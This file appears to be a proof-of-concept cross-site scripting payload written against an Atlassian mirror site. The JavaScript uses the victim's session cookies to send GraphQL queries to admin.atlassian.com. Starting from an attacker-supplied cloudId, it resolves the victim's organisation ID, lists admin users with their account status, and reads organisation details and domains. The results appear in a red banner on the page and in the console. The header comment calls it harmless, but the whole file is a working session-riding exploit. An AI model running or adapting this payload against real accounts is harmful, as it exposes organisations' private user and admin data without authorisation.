// Harmless PoC for the wac-web atl-paas mirror. Discovers orgId via tenantContexts, lists admin users. Nothing is exfiltrated.
(async function(){
  document.title = 'XSS-TRUSTED on ' + location.host;
  var hdr = document.createElement('div');
  hdr.id = 'xss-trusted-banner';
  hdr.style.cssText='position:fixed;z-index:2147483647;top:0;left:0;right:0;background:#c00;color:#fff;font:14px/1.4 monospace;padding:8px 12px;white-space:pre;max-height:70vh;overflow:auto';
  hdr.textContent = 'XSS-TRUSTED executing on ' + location.host + ' (referrer=' + document.referrer + ')';
  document.documentElement.appendChild(hdr);
  function line(s){ hdr.textContent += '\n' + s; console.log('[xss-trusted] ' + s); }
  var AGG = 'https://admin.atlassian.com/gateway/api/graphql';
  // The victim's cloudId is passed in the URL fragment by the attacker (discovered from an earlier run on www).
  var cid = (location.hash || '#').slice(1) || 'aca58d1b-0ea2-4016-b7fb-53eca3160d0f';
  line('using victim cloudId=' + cid);
  async function gq(n,q,v){
    var r = await fetch(AGG,{method:'POST',credentials:'include',headers:{'content-type':'application/json'},body:JSON.stringify({operationName:n,query:q,variables:v})});
    return {status:r.status, json: await r.json()};
  }
  try {
    var tc = await gq('TC','query TC($c:[ID!]!){tenantContexts(cloudIds:$c){cloudId orgId hostName}}',{c:[cid]});
    var ctx = (tc.json && tc.json.data && tc.json.data.tenantContexts || [])[0];
    line('tenantContexts status=' + tc.status + ' -> ' + JSON.stringify(ctx));
    if (ctx && ctx.orgId) {
      var u = await gq('U','query U($o:String!){admin_users(orgId:$o,first:5){edges{node{name accountStatus}}}}',{o:ctx.orgId});
      var users = (u.json && u.json.data && u.json.data.admin_users && u.json.data.admin_users.edges || []).map(function(e){return e.node.name + '(' + e.node.accountStatus + ')';});
      line('admin_users status=' + u.status + ' org=' + ctx.orgId + ' users=' + JSON.stringify(users));
      var o = await gq('O','query O($o:ID!){admin_orgDetails(orgId:$o){name domains{domainName status}}}',{o:ctx.orgId});
      line('admin_orgDetails=' + JSON.stringify(o.json.data || o.json.errors).slice(0,250));
    }
  } catch(e) { line('admin chain failed: ' + e.message); }
})();
